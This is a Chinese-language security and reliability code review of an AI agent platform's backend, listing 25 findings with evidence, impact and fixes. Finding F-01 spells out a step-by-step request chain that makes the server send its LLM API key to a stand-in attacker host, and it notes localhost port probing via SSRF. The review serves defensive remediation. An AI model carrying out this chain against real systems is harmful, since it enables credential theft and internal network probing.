# W10-1 后端代码评审（Independent Reviewer）

> **日期**：2026-12-29 · **角色**：独立 Reviewer（只读评审，不改产品代码）  
> **基线**：`main` @ `f69bf9f`，worktree 分支 `w10-review-backend`（Orca 工作区）  
> **范围**：`app/**`、`alembic/**`、`tests/**`，并与 `docs/api/**`、`docs/engineering/**`、`docs/adr/**` 交叉核对。  
> **方法**：静态阅读全量后端结构 + 关键路径逐行核对；用 `uv sync --frozen`、`uv run ruff check .`、`uv run pytest -q` 采集基线；对 2 个边界行为做了最小 Python 复现（见文末「验证与限制」）。  
> **说明**：结论按「先证据、再影响、再修复/测试」组织。未实跑的行为均标注为静态推断；基线测试结果见 §1。

---

## 0. Top 结论：对线上演示与生产最有影响的 5 个风险

| 排名 | 风险 | Severity | 线上演示（`DEMO_SHARED_OWNER=true`） | 生产（多用户/长跑） | 关键证据 |
|---|---|---|---|---|---|
| 1 | **任意 owner 可用 `/api/providers` + `/test` 把服务端环境密钥（`SYSTEM_LLM_API_KEY` 等）发到自己的 `base_url`**，同时具备 SSRF 能力 | **P0** | **已被放大**：任何访客 `bootstrap` 后即可创建 owner Provider；`deploy/k8s/configmap.yaml:24,28` 开启共享 owner 且使用 `openai_like` 系统 Provider | 同样成立：匿名 owner 即可操作，无需越权 | `app/domain/providers.py:207-216,237-280,314-335`；`app/api/providers.py:101-120,227-240`；`app/agent_runtime/models.py:300-325,449,651-680` |
| 2 | **Watchdog 会杀死合法等待用户输入的 HITL 工单**：暂停后 `assignment` 保持 `running`、`started_at` 不重置，`awaiting_answer` 超过 30 分钟即被 `_fail_timed_out_assignments` 置 `failed`；用户迟到回答被静默吞掉 | **P0** | HITL 暂停超过 30 分钟（或暂停等待 + 恢复运行累计超 30 分钟）必现；审批/提问卡永远无法真正继续 | 审批类 HITL 生产场景一旦等待 >30 分钟全部失败；恢复运行也可能被中途杀掉 | `app/domain/watchdog.py:150-198`（184 只排除终态）、`:424-450`；`app/domain/tickets.py:234-245`；`app/worker/attempt.py:1251-1253`；`tests/test_w7_quality_edges.py:560-680`（只造 5 分钟前的 assignment，漏测） |
| 3 | **Worker 任务没有真正的自动重试/停滞恢复**，而文档声明「Procrastinate 至少一次重试」；一次瞬时异常或 SIGKILL 就可能让事件/工单/构建永久停在非终态（Milo 流式回复、资产任务还会各自留下永久 `processing`/`running` 行） | **P1** | 演示中表现为「发了消息没反应 / 构建卡住」，需人工重试或重启 | 线上需要手工介入；队列堆积、用户投诉来源 | `app/worker/tasks.py:91-92,109-110,132-133,150-151,173-174,223-224,247-248,265-266`；虚环境 `procrastinate/tasks.py:89` 默认 `retry=False`；`docs/engineering/idempotency.md:5,134`；F-03/F-04 |
| 4 | **同一 `running` assignment 没有 run 级 claim/fencing**：两个 `run_ticket_attempt`（同线程追问触发/重复投递）可并发启动两次 Nova run，覆盖 `run_id`、重复创建 HITL 请求/卡片、双倍 token 消耗 | **P1** | 追问连发/重试时可触发；并发 2 的 worker 即满足条件 | 并发追问或任务重投会重复执行同一工单；账单与状态双写 | `app/worker/attempt.py:1005-1058,1102-1117`；`app/worker/inbox_processor.py:431-466,535`；`app/worker/tasks.py:347-364`；`app/agent_runtime/hitl.py:131-215` |
| 5 | **全局 Eval run（`project_id=null`）跨 owner 可写**：任意 owner 可读取、**取消**、裁决其他 owner 创建的全局 run；与隔离文档口径冲突 | **P2** | 演示 owner 本就共享（文档已披露）；但若关闭共享 owner，跨 owner 取消仍然成立 | `/api/eval/runs` 全局运行被其他 owner 取消/写入分歧；隔离契约失真 | `app/domain/eval.py:233-250,414-455,506-530,657-675`；`app/api/eval.py:234-245,292-306`；`docs/engineering/identity-and-isolation.md:44`；`tests/test_w2_06_api.py:522-576` |

> 如果只看演示前必须修的 3 件事：**#1（密钥外带）**、**#2（HITL 超时误杀）**与 **#3（任务持久化与恢复）**。紧随其后值得排期的是 F-04（资产任务僵尸）、F-06（依赖成环）、F-07（Issue 状态机）、F-08（锁序死锁）与 F-16（重复 Nova 运行）。

---

## 1. 基线结果（本次实际运行）

| 检查 | 命令 | 结果 | 耗时 |
|---|---|---|---|
| 依赖同步 | `uv sync --frozen` | 成功（之后 ruff/pytest 正常启动） | — |
| Lint | `uv run ruff check .` | **All checks passed!**（0 findings） | real 0.26s / user 0.13s / sys 0.08s |
| 测试 | `uv run pytest -q` | **599 passed, 1 skipped**（退出码 0） | `478.51s (0:07:58)`（wall `real 483.29s`，含临时 PG 启动/迁移与 pytest 启动开销） |

> 测试使用 `tests/conftest.py` 的临时本地 PostgreSQL（`initdb`/`pg_ctl`，不依赖外部网络/LLM）；1 个 skip 位于 `test_w3_security_*` 之前的平台/集成用例集中（输出标记 `s`，未影响通过数）。基线期间工作树无产品代码改动。
> 本次评审没有修改 `app/`、`tests/`、`alembic/`、`docs/api/` 等既存文件；唯一新增文件为本报告。详见 §5。

---

## 2. Findings 总表

> `ID | Severity | 文件:行 | 问题与证据 | 影响 | 建议修复或测试思路`。P0/P1 的代码片段见 §3；P2/P3 细节见 §4 与对应章节。

| ID | Severity | 文件:行 | 问题与证据 | 影响 | 建议修复或测试思路 |
|---|---|---|---|---|---|
| F-01 | **P0** | `app/domain/providers.py:207-216,237-280,314-335`；`app/api/providers.py:101-120,227-240`；`app/services/provider_probe.py:43-120`；`app/agent_runtime/models.py:300-325,449,651-680` | owner 可创建 `openai_like` Provider，`api_key_ref` 允许 `SYSTEM_LLM_API_KEY`/`DEEPSEEK_API_KEY` 等**服务端环境变量名**，`base_url` 允许任意 https 主机（仅 http 限制为 localhost），`/test` 会 `resolve_secret()` 读取真实密钥并通过模型客户端发往该 `base_url` | 任意匿名 owner（演示环境任何人）可把平台 LLM Key 发到自己的 HTTPS 端点；也可对任意 https 内部地址/`localhost` 发起 SSRF 探测 | 把 owner scope 的 `api_key_ref` 白名单与服务端运维 ref 分离（owner 只能引用自己创建/提供的密钥，或 `SYSTEM_LLM_*` 仅允许 system scope 使用）；`base_url` 做 SSRF 防护（禁止私网/链路本地/元数据地址，DNS 解析后校验）；为「owner + SYSTEM_LLM_API_KEY + 外部 base_url」写 422 拒绝测试与无密钥泄露断言 |
| F-02 | **P1** | `app/worker/tasks.py:91-92,109-110,132-133,150-151,173-174,223-224,247-248,265-266`；虚环境 `.venv/.../procrastinate/tasks.py:89`（默认 `retry=False`）；`docs/engineering/idempotency.md:5,134`；`docs/implementation/deploy.md:263` | 只有 `auto_name` 显式设置 `retry=0`；其余任务均未配置 `retry`，Procrastinate 默认 `retry=False`；worker 启动只 `prune_stalled_workers`，未调用 `get_stalled_jobs` 重投 `doing` 任务（`procrastinate/worker.py:479-486`；包内无调用点） | 任务抛异常即进入 failed 不再重试；SIGKILL 后 job 永久 `doing`；与文档「至少一次重试」「任务可重放」不符；inbox 事件无 watchdog 兜底 | 给幂等任务配置有界重试策略（指数退避 + 抖动）；增加周期 stalled-job 清扫（`get_stalled_jobs`）或孤儿 `received/processing` 事件扫描任务；补崩溃/异常注入测试并同步文档口径 |
| F-03 | **P1** | `app/worker/inbox_processor.py:965-987`；`app/domain/inbox.py:359-405,544-545`；`app/domain/inbox.py:379-390`；`app/worker/attempt.py:1446-1448`；`app/api/events.py:177-195` | `_stream_milo_reply` 在提交 `start_milo_reply`（新建 `bot` 消息 `status=processing`）后崩溃；重投时 `start_milo_reply` 对 `processing` 返回 `("skip")`，`_stream_milo_reply` 直接 `return True, None`，`_create_milo_reply` 返回既有 processing 行不更新；inbox 重试只接受 `event.status == "failed"`；watchdog 不扫 inbox/消息；此外 `_call_milo`/`_stream_milo_reply` 调 `runtime.start_run` 没有 `cancel_check`/deadline（`inbox_processor.py:472,1043-1150`），挂起 LLM 会占死 worker 并发槽 | 用户面前出现永久「正在输入」的 bot 消息；事件也可能停在 `processing`；无自动收敛路径；挂起调用占满 worker | `start_milo_reply` 增加租约/过期判定（例如 `processing` 超过阈值可重置并清理旧 delta）；为 `messages(status=processing)`/`inbox_events(status=processing)` 增 watchdog 收敛（失败卡 + 可重试）；给 Milo 调用加超时/取消检查；补「预置 processing 回复 + 重投」回归测试 |
| F-04 | **P1** | `app/worker/asset_jobs.py:127-166`（尤其 144-146、165）；`docs/engineering/idempotency.md:103,134` | phase 1 事务提交 `job.status="running"`、`asset.status="processing"` 后，phase 2（文件处理/生成）与 phase 3（落库）之间崩溃；重投时 `if job.status != "queued": return "idempotent"`，永远不再处理；无租约、无 watchdog | 资产/上传/生成永久停留在 `processing`，画布节点卡住，只能删除重建 | 以 `started_at`+租约允许重新领取超时 `running` job，或把 `running` 状态改为处理完成前的可回收态；增加「phase1 后崩溃→重投恢复」测试（可用 monkeypatch 在 phase 2 抛异常） |
| F-05 | **P2** | `app/domain/eval.py:233-250,414-455,506-530,657-675`；`app/api/eval.py:234-245,292-306`；`app/api/schemas_eval.py:52`；`docs/engineering/identity-and-isolation.md:44`；`tests/test_w2_06_api.py:522-576` | 所有 Eval 查询/取消/分歧接口把 `project_id IS NULL` 全局 run 暴露给**任意 owner**，且未校验 `EvalRun.owner_token_hash`；API 允许创建 `project_id=null` run；隔离文档称唯一全局例外是 CLI run（`EVAL_CLI_OWNER_TOKEN_HASH`），但代码按 `project_id IS NULL` 判定全局；测试 `test_w2_06_api.py:522-576` 还断言 Owner B 能看到非 CLI 的 global run | 其他 owner 可读取 run 详情/报告、**取消**正在运行的全局 run、裁决其 open 分歧；跨 owner 写入破坏隔离不变量；`eval_summary` 全局指标被污染 | 全局可见条件收紧为 `project_id IS NULL AND owner_token_hash == EVAL_CLI_OWNER_TOKEN_HASH`（或记录独立 `is_global` 标志）；全局 run 对其他 owner 只读、取消/裁决仅创建者或 CLI owner；同步更新 `docs/api/08`、`identity-and-isolation.md` 与 `test_w2_06_api.py` |
| F-06 | **P2** | `app/domain/issues.py:534-560,989-1037`；`app/api/issues.py:316-330` | `add_dependency` 读取全部依赖边做环检测（`_would_create_cycle`），随后插入 `IssueDependency`；全程没有 `lock_project`、`FOR UPDATE`、串行化隔离或唯一约束防环；`add_dependency_endpoint` 仅按 owner 取 issue | 并发请求 `A→B` 与 `B→A` 可同时通过检测并提交，持久化依赖环；两个 Issue 永远 `blocked`，DAG 出现不可达层 | 在 `add_dependency` 内先 `lock_project(session, project.id)`（或按 UUID 顺序锁两条 issue 行 + 事务级 advisory lock）再做环检测与插入；补双连接并发测试；为「无环」加数据库层检查或触发器/物化路径方案 |
| F-07 | **P2** | `app/domain/issues.py:898-905`；`app/agent_runtime/milo_tools.py:1274-1356`；`docs/engineering/lifecycle-state-machines.md:153` | `patch_issue` 对 `status` 只做枚举校验，没有迁移矩阵：`todo`/`in_progress` 可直接写 `done`，`done` 也可回到任意状态；Milo `update_issue` 把模型给出的 `status` 原样传入；文档只承认 Milo 的缺口，但 owner API 同样没有「从 `in_review` 验收」硬约束 | 自动化/模型可绕过人工验收直接关闭 Issue；`notify_dependents_ready` 被提前触发；看板进度与依赖就绪语义被污染 | 在 `patch_issue` 增加状态迁移校验（至少 `done` 仅允许从 `in_review`，或要求显式 `owner_accept` 标记）；Milo 工具层禁止/降级 `status=done`；补非法迁移 409/422 与 Milo 工具测试 |
| F-08 | **P2** | `app/domain/versions.py:1042-1046`；`app/worker/version_pipeline.py:1667-1692` | `restore_version` 锁顺序为：advisory conversation → advisory project → 行锁 conversation → project → version；`evaluate_manual_edit_version` 落库阶段行锁顺序为：version → project → conversation（顺序相反） | 同一项目同时执行「恢复版本」与「手动编辑构建完成」可能触发 PostgreSQL 死锁（40P01），API 返回未捕获 500 且一侧工作回滚 | 统一全局锁顺序：手动编辑落库先取 `lock_project`/`lock_conversation` 或按 conversation→project→version 行锁；抽公共锁定 helper；用两连接并发测试覆盖 |
| F-09 | **P2** | `app/api/home.py:167-220,376-385`；`app/worker/home_router.py:61-84`；`app/core/db.py:36-48` | `POST /api/home/messages` 在 HTTP 请求线程内同步调用一次 Milo LLM 路由（`runtime.start_run`），此时请求级 `Session` 已开始事务/占用连接池连接，且 LLM 调用无显式超时；DB 池 20+20、AnyIO 线程池 40 | 并发首页消息会把线程/连接占用到 LLM 返回；高并发或上游慢时连接池饥饿拖垮全部 `/api`；客户端重试会重复消耗 LLM | 将路径判定移入 Worker（先入队再说）/或调用 LLM 前显式结束只读事务并释放连接；给同步路由调用加严格超时与并发上限；压测/故障注入测试 |
| F-10 | **P2** | `app/domain/conversations.py:155-210`；`app/api/home.py:78-97,178-180,219` | `ensure_main_conversation` 先 `SELECT` 再插入，无锁、无唯一约束；`_is_reusable_bootstrap_default` 计数也在无锁下判断；同一新项目并发两条首页消息会创建两条「主聊天」会话 | 同一项目出现多个主会话，后续消息分散到不同线程；首页最近会话/追问链路出现分裂 | 用 `lock_project`/`lock_owner` 串行初始化，或在 `conversations` 上增加「每项目主线程」唯一约束/幂等 upsert；补并发测试 |
| F-11 | **P2** | `docs/api/12-errors-enums-schemas.md:9-10`；`docs/api/10-events-sse.md:39`；`app/domain/serialize.py:102,207,387`；`app/domain/events.py:73-95`；`app/api/events.py:84`；`docs/engineering/idempotency.md` §7 | 文档承诺资源 ID 带前缀（`prj_`/`i_`/`m_`/`v_`/`as_`）→ 实际全是裸 UUID 字符串；文档承诺服务端写入使用数据库时钟 → 实际大量 Python `datetime.now(UTC)`；`docs/api/10:39` 写 `hello.replayed:false` → 代码发送 `cursor is not None`；`idempotency.md` §7 引用已不存在的 `tests/test_s1_02*` | 前端/外部集成按文档解析前缀或按 DB 时钟做比较会出错；文档作为「唯一事实来源」失真；审计证据链断点 | 二选一：改实现（加前缀/统一 `func.now()`）或改文档；新增契约测试断言响应 ID/时间/字段；本项建议优先修文档并在 API 测试中锁定，同步修正过时证据指针 |
| F-12 | **P3** | `app/domain/webhooks.py:285-292` | 公共入口对 `X-Super-Atoms-Timestamp` 先 `isdigit()` 再 `int(raw_timestamp)`，未限制长度；Python 3.13 对超过 4300 位整数字符串抛 `ValueError`（已实测），未捕获 → 500 | 任何未认证请求可让 webhook 端点返回 500 而非 401，产生错误日志噪音 | `raw_timestamp` 限制长度（如 ≤20）并捕获 `ValueError` 统一返回 `401 webhook_timestamp_invalid`；增加 5000 位数字 header 测试 |
| F-13 | **P3** | `app/api/home.py:183-198`；`app/worker/home_router.py:76-104` | `_resolve_home_target` 对 `_route_home_message` 的 `Exception` 统一降级为新建项目；`route_home_message` 自身也把所有 LLM/解析异常降级为 `new_project` 决策 | 路由逻辑/Provider 配置错误被静默掩盖，表现为每次都新建项目；问题难从 API 响应与指标发现 | 区分可降级外部错误与内部异常（内部异常记录并暴露 5xx 或明确降级原因）；在事件/响应中返回降级原因；补错误路径测试 |
| F-14 | **P3** | `tests/test_w2_06_api.py:522-576`；`tests/test_w2_05_providers.py:571-572`；`tests/test_pipeline_s1_04.py:1079`；`tests/test_platform_limits.py:61-62,347,389,432,612,664`；`tests/test_import_boundaries.py:38,68,116` | 测试缺口与测试质量问题：没有覆盖「owner Provider + SYSTEM_LLM_API_KEY + 外部 base_url」拒绝、**HITL 暂停超过 30 分钟被 watchdog 误杀**（`test_w7_quality_edges.py:560-680` 的 assignment 只有 5 分钟）、流式回复崩溃恢复、asset_job 崩溃恢复、并发依赖成环、全局 Eval 被他人取消；反而有测试固定了全局可见（`test_w2_06_api.py:522`）与 `processing → ignored` 语义；`test_platform_limits.py` 多个用例用 `_today_utc()` 在 UTC 午夜边界可能抖动；`test_import_boundaries.py:116` 名称仍称 agent_runtime 为「empty skeleton」 | 上述 P0/P1/P2 问题在回归中不会被发现；修复 F-05 会直接与既有测试冲突；午夜边界会产生假红 | 为 F-01~F-08、F-15~F-18 增加行为级回归测试（并发、崩溃注入、跨 owner 矩阵）；token 预算测试注入固定 `now`；修正过时测试名/注释；同步修正被旧行为绑定的断言 |
| F-15 | **P0** | `app/domain/watchdog.py:150-198,424-450`；`app/domain/tickets.py:234-245`；`app/worker/attempt.py:1251-1253`；`docs/engineering/lifecycle-state-machines.md:116` | `_fail_timed_out_assignments` 只跳过终态 Ticket（`:184`）；暂停后 assignment 保持 `running` 且 `started_at` 不变（`record_pause` 只改 `assignment.updated_at`），因此 `awaiting_answer` 工单在 30 分钟后被 `fail_attempt` 置失败；pending request 仍为 pending，用户回答后 `resume_requirement` 因终态返回 idempotent 被静默吞掉；恢复运行的 assignment 仍按原始 `started_at` 计时，运行中也可能被误杀 | HITL 审批/提问超过 30 分钟必失败；长 Nova + 暂停重跑累计超 30 分钟被中途终止；与文档「等待用户不是卡住」矛盾 | 超时规则跳过 `awaiting_answer/awaiting_review`（尤其仍有 pending request 的工单），或改用「最近活动时间/恢复时间」计时；暂停/恢复时记录 `paused_at`/`resumed_at` 或刷新 `started_at`；补「60 分钟前开始 + pending request」watchdog 不失败测试 |
| F-16 | **P1** | `app/worker/attempt.py:1005-1058,1102-1117`；`app/worker/inbox_processor.py:431-466,535`；`app/worker/tasks.py:347-364`；`app/agent_runtime/hitl.py:131-215` | `_run_ticket_attempt` 只对 `assignment.status in (done,failed,cancelled)` 短路，`running` 会继续创建新 run；同线程追问问在 ticket `queued` 时为每个事件 `_enqueue_run_attempt`（立即入队无 `queueing_lock`，只有延迟重投分支有锁）；两个 job 在 worker 并发 2 下可同时启动 Nova，`save_run_refs` 覆盖 run_id，暂停时 `create_requests_from_requirements` 无 requirement 去重会写重复 request/card | 同一工单并发两个 Nova run：double LLM 成本、run_id 互相覆盖、恢复锚点错乱、重复审批卡 | 增加 run 级 claim/fencing（在 ticket 行锁内 CAS `runtime.active_run_id` 或新增 assignment lease/start token，已 running 且未过期时返回 `already_running`；resume 走专用路径）；立即入队也使用 per-ticket `queueing_lock`；补并追问/重复投递并发测试 |
| F-17 | **P2** | `app/worker/attempt.py:903-954`（916-917、953-954） | 准入包装器在 ticket 非 `queued` 或已请求取消时返回 `runnable=False`，随后**直接调用 `_run_ticket_attempt` 跳过限流器**；`working` 工单的重复投递/恢复路径因此不占用 owner/global run 槽位 | 并发准入上限被绕过，重复/恢复 run 可突破 `RATE_LIMIT_MAX_ACTIVE_RUNS_*`，放大 F-16 的资源消耗 | 准入判断与是否真正开始 run 解耦：凡实际进入 `_run_ticket_attempt` 的路径都先 acquire（或仅在确认无运行时直接返回）；对 `working` 工单用 token 幂等而非跳过限流；补限流测试 |
| F-18 | **P2** | `app/worker/attempt.py:1436-1470` | `retry_card_action` 的 `inbox:` 分支用 `session.get` 读 event/ticket（无 conversation/project advisory lock、无 `FOR UPDATE`），随后改 `event.status=received`、`ticket.stage=queued`；同级 `ticket:` 分支（`:1409-1416`）正确加锁 | 与并发 `cancel_ticket`/事件 finalize 竞争：已 `done+stopped` 的工单可被重试「复活」为 `queued`（非法迁移），或覆盖 `cancel_requested_at`、丢失停止语义 | 与 `ticket:` 分支一致：先 `lock_conversation/lock_project`，`FOR UPDATE` 重读 event/ticket，校验 `ticket.stage` 仍为 failed 且未请求取消后再重置；补并发 cancel vs retry 测试 |
| F-19 | **P3** | `app/worker/inbox_processor.py:233-274` | `_process_conversation_queue_locked` 的循环只对 `deferred/not_found/(ignored,failed)` 提前返回；队列排空后 `selected_id` 回退到已终态的 `given_event_id`，`_process_single_event` 返回 `idempotent` 不触发退出，循环跑满 50 次，每次额外开 2 个事务并取会话 advisory lock | 正常会话队列每条消息多出约 100 次无意义事务/锁竞争，放大 DB 负载与延迟 | 当 `row is None` 且 given event 已终态（或 `result == "idempotent"` 且 given 事件终态）时直接返回；改为 `while` + 明确退出条件；测试断言事务/调用次数 |
| F-20 | **P3** | `app/worker/inbox_processor.py:82-93`（88-89） | `_EVENT_LOCKS` 超过 1024 时 `clear()` 整个字典，可能删除其他线程正持有的 Lock；两个线程随后可各持不同锁对象处理同一事件（Milo LLM 调用在 DB 锁之外，可能双重流式/重复决策） | 高基数事件/长跑下偶发并发重复处理；内存清理逻辑本身不是线程安全语义 | 仅在确认无等待者/持有者时清理（引用计数或 `WeakValueDictionary` + 上限），或改为按 ID 分片的固定大小锁数组；补并发清理测试 |
| F-21 | **P3** | `app/domain/requests.py:197-198` | `respond_to_request` 在过期分支先 `session.commit()` 再 `raise AppError(410)`；与其余 domain「调用方持有事务」约定不一致（`enqueue_message` 明确 caller owns transaction） | 提前提交调用方当时所有未提交修改、释放行锁与会话锁，破坏事务原子性；在复合调用中可能持久化半成品 | 由 API 层在捕获 `request_expired` 前决定提交，或用返回结果而非异常携带过期状态；domain 内只 `flush`，不 commit；补事务边界测试 |
| F-22 | **P3** | `app/domain/watchdog.py:354-385,399-400` | `_block_or_fail_stale_tickets` 的 working 分支不检查 `cancel_requested_at`，会把已请求停止的工单按 `watchdog_stuck` 置 `failed` 而不是 `done/stopped`；queued 分支直接 `ticket.cancel_requested_at = None` 清掉用户 STOP | 若 `cancel_ticket` 任务延迟超过 900s（结合 F-02 无重试），用户停止请求被丢弃或结果误报为 failed | 两个分支先检查 `cancel_requested_at` 并调用 `stop_ticket` 收尾；不清空取消标记（除非明确回滚取消）；补延迟 STOP 测试 |
| F-23 | **P2** | `app/domain/webhooks.py:50-60`；`app/core/config.py:184`；`deploy/k8s/configmap.yaml`（无 `WEBHOOK_SECRET_KEY`）；`docs/engineering/idempotency.md` §2.2 | `_master_key()` 在 `WEBHOOK_SECRET_KEY` 未配置时回退为 `SHA256("super-atoms:webhook-master:" + DATABASE_URL)`；生产 ConfigMap 未设置该 key，实际走回退；文档只说「由 master key 派生」，未披露回退值来源 | 任何拿到 `DATABASE_URL`（日志/备份/k8s secret/排障包）的人可推导所有 webhook 签名密钥并伪造合法入站事件；密钥轮换等同于轮换数据库密码 | 生产必须强制 `WEBHOOK_SECRET_KEY`（未设置时 fail-fast 或拒绝启用 webhook），并写上线检查清单；文档补充派生规则与轮换流程；测试覆盖「未配置主密钥时的行为」 |
| F-24 | **P3** | `app/domain/webhooks.py:274-275`；`app/api/middleware.py:126-131` | 入站 webhook 在时间戳/HMAC 校验前先检查 `endpoint.enabled`，返回 403（未知端点 404、签名错 401）；限流在读取 body 前按端点/IP 计数 | 仅凭泄露的 webhook UUID 即可在无密钥情况下探测 enabled/disabled 状态；未签名垃圾请求也会消耗端点 60 次/分桶，可把真实发送方挤到 429 | 先做时间戳窗口 + HMAC 校验再做 enabled 判断（或在错误响应上统一为 401）；考虑对失败签名单独计数/更严格限流；补状态探测与配额耗尽测试 |
| F-25 | **P3** | `app/api/session.py:38-85`；`app/api/middleware.py:39-41`；`app/core/ratelimit.py:396-404` | `POST /api/session/bootstrap` 允许无 Origin，且对方不带 Cookie 时每次调用都会新建 Owner + 默认 Project + Policy + 内置 Skills 快照（`ensure_owner_workspace`）；该路径只受 IP 桶 600 次/分限制 | 匿名脚本可低成本制造大量 owner/项目/skills 行造成 DB 膨胀；跨站表单 POST 也能让访客被换成新匿名 owner（无数据丢失，但会话被重置） | 对 bootstrap 增加更严格的独立 IP 限流/验证码或延迟；允许无 Origin 时限制只对已有 Cookie 复用、新 owner 需同源；补滥用/跨站测试 |

---

## 3. P0 / P1 证据片段

### F-15：Watchdog 误杀等待用户输入的 HITL 工单（P0）

```python
# app/domain/watchdog.py:150-198（节选）
conditions = [
    Assignment.status == "running",
    or_(
        and_(Assignment.started_at.is_not(None), Assignment.started_at <= run_cutoff),
        and_(Assignment.started_at.is_(None), Assignment.created_at <= run_cutoff),
    ),
]
...
for assignment in assignments:
    ticket = session.scalar(select(Ticket).where(Ticket.id == assignment.ticket_id).with_for_update()...)
    if ticket is None or ticket.stage in TERMINAL_TICKET_STAGES:   # :184 —— awaiting_answer 不在终态集合
        continue
    ...
    fail_attempt(session, ticket=ticket, assignment=assignment, message=message,
                 error_code="watchdog_timeout", ...)
```

```python
# app/domain/tickets.py:234-245（record_pause）
def record_pause(...):
    now = datetime.now(UTC)
    assignment.updated_at = now                  # 只更新 updated_at
    ticket.stage = "awaiting_answer"
    ticket.updated_at = now
    # assignment.status 仍为 "running"，started_at 保持真实开始时间
```

- `_fail_timed_out_assignments` 在 `run_watchdog_tick` 中先于 `_block_or_fail_stale_tickets` / `_fail_stale_awaiting_answer` 执行（`watchdog.py:424-450`）。
- 只要工单在 `awaiting_answer` 时该 assignment 的 `started_at` 早于 `now-1800s`（默认 `WATCHDOG_RUN_TIMEOUT_SECONDS=1800`），`fail_attempt` 就把 ticket 置 `failed`，尽管它还有一个 `pending` 的 request（用户只是在思考/等待审批）。
- 之后用户点击审批/回答：`respond_to_request` 把 request 置 `answered` 并成功返回，随后入队的 `resume_requirement` 在 `ticket.stage in TERMINAL_TICKET_STAGES` 时返回 `"idempotent"`（`app/worker/attempt.py:1251-1253`）——答案被静默忽略，运行永远不会继续。
- 更隐蔽的第二条路径：暂停后恢复的 assignment 不重置 `started_at`；若暂停了 10 分钟再恢复（Nova 正常跑 18–20 分钟），总时长会跨过 30 分钟，watchdog 会在恢复运行中途把 assignment fail 掉。
- 这与 `_resume_stuck_anchor` 的注释「等待用户不是卡住」直接矛盾（`app/domain/watchdog.py:225-227`），也违反 `docs/engineering/lifecycle-state-machines.md:116`（`awaiting_answer → failed` 只应发生「恢复超时 / 请求过期」）。
- 现有测试 `tests/test_w7_quality_edges.py:560-680` 用 `_insert_assignment(..., started_minutes_ago=5)`，因此没有覆盖旧 `started_at` 的合法暂停，问题未被回归捕获。

**修复建议**：在 `_fail_timed_out_assignments` 中跳过 `ticket.stage in ("awaiting_answer", "awaiting_review")`（至少跳过存在 `Request.status="pending"` 或 `cancel_requested_at` 的工单）；把运行超时的计时基准从 assignment 原始 `started_at` 改为「最近一次 run/恢复开始时间」（`record_pause`/`resume_requirement` 写入 `resumed_at` 或刷新 lease）；补回归测试：ticket `awaiting_answer` + 60 分钟前的 running assignment + pending request → watchdog 后保持 `awaiting_answer`，以及恢复运行中超过 30 分钟不被误杀（或按新的 lease 语义处理）。

### F-01：owner Provider 可读取服务端 Secret 并发往任意 `base_url`（P0）

**链路**：

1. `/api/providers/secret-refs` 与 `allowed_secret_ref_names()` 把 `SYSTEM_LLM_API_KEY` 及常见供应商环境变量名列为允许的 `api_key_ref`：

```python
# app/domain/providers.py:207-216
BASE_SECRET_REFS: tuple[str, ...] = (
    "SYSTEM_LLM_API_KEY",
    "DEEPSEEK_API_KEY",
    "OPENAI_API_KEY",
    ...
)
# app/domain/providers.py:237-246
def allowed_secret_ref_names(settings: Settings | None = None) -> list[str]:
    ...
    names.append(system_ref)
    for ref in BASE_SECRET_REFS: ...
# app/domain/providers.py:268-280
def validate_api_key_ref(value: Any) -> str:
    ref = value.strip()
    if ref not in allowed_secret_ref_names():
        raise AppError("invalid_api_key_ref", ...)
    return ref
```

2. `validate_base_url` 只限制 scheme / 禁止 userinfo / `http` 仅 localhost，**不限制目标主机**：

```python
# app/domain/providers.py:314-335
def validate_base_url(value: Any, *, required: bool, field: str = "base_url") -> str | None:
    ...
    parsed = urlsplit(trimmed)
    if parsed.scheme not in {"http", "https"} or not parsed.hostname:
        raise ...
    if parsed.scheme == "http" and parsed.hostname.lower() not in _LOCAL_HOSTS:
        raise ...
    return trimmed
```

3. owner 可以创建该 Provider（`app/api/providers.py:101-120`），随后 `POST /api/providers/{id}/test`（`app/api/providers.py:227-240`）调用 `probe_provider` → `test_connection`（`app/services/provider_probe.py:43-120`）→ `build_model` → `resolve_secret`：

```python
# app/agent_runtime/models.py:300-316
def resolve_secret(api_key_ref: str, ...):
    source = env if env is not None else os.environ
    value = source.get(api_key_ref)
    if not value:
        settings = get_settings()
        if api_key_ref == settings.system_llm_api_key_ref and settings.system_llm_api_key:
            value = settings.system_llm_api_key.get_secret_value()
    ...
# app/agent_runtime/models.py:449
key = resolve_secret(str(provider.api_key_ref), env=env)
```

在线配置是 `DEMO_SHARED_OWNER: "true"`、`SYSTEM_LLM_ADAPTER: "openai_like"`（`deploy/k8s/configmap.yaml:24,28`），`SYSTEM_LLM_API_KEY` 来自 Secret（`deploy/k8s/worker.yaml` 的 `llm-credentials`）。任何访客只要：

1. `POST /api/session/bootstrap` 拿到 owner Cookie；
2. `POST /api/providers` 创建 `kind=llm, adapter=openai_like, base_url=https://attacker.example/v1, api_key_ref=SYSTEM_LLM_API_KEY, default_model=x, capabilities={tool_calling:true, structured_output:true}`；
3. `POST /api/providers/{id}/test`；

就会让服务端把 `SYSTEM_LLM_API_KEY` 作为 OpenAI Bearer Token 发到 attacker 服务器。  即使 `/test` 被限制，后续把该 Provider 设为默认/绑定到 Agent 也会在真实 run 中携带该密钥访问 attacker URL。`http://localhost` 白名单还会让 owner 借 `/test` 探测 web/worker Pod 的本地端口（如 8765 mock MCP、8080 内部服务）。

**修复建议**：
- owner scope 与 system scope 使用两套 Secret 引用集合：owner 只能引用 owner 自己配置的密钥（或只允许「未在服务端配置值」的 ref），禁止 owner 引用 `SYSTEM_LLM_API_KEY` 及任何由运维注入的 env ref；`system` Provider 的关键字只出现在 `/api/providers/secret-refs` 的 system 语义里，或从公开响应中移除。
- `base_url` 增加 SSRF 防护：解析后拒绝 loopback/私网/链路本地/云元数据地址；不要只做字符串检查，要防止 DNS 重绑定（连接时再校验或使用受控出网代理）。
- 若业务确实需要「复用系统 key 走自定义 endpoint」，应改成显式服务端代理/白名单 endpoint，并单独授权，而不是让 owner 自填 `base_url`。
- 回归测试：`test_owner_provider_cannot_reference_system_secret_with_external_base_url`（创建 422 或测试时 mock transport 断言不出现 `Authorization: Bearer <SYSTEM_LLM_API_KEY>`）；以及私网 `base_url` 拒绝测试。

### F-16：同一 `running` assignment 可并发启动两次 Nova run（P1）

```python
# app/worker/attempt.py:1038-1058
if assignment is None or assignment.project_id != ticket.project_id:
    return "no_assignment"
if assignment.status in ("done", "failed", "cancelled"):
    return "idempotent"           # status == "running" 继续执行
if ticket.stage in ("awaiting_answer", "awaiting_review"):
    return "waiting"
...
else:
    ...
    run_id = str(uuid.uuid4())
    ...
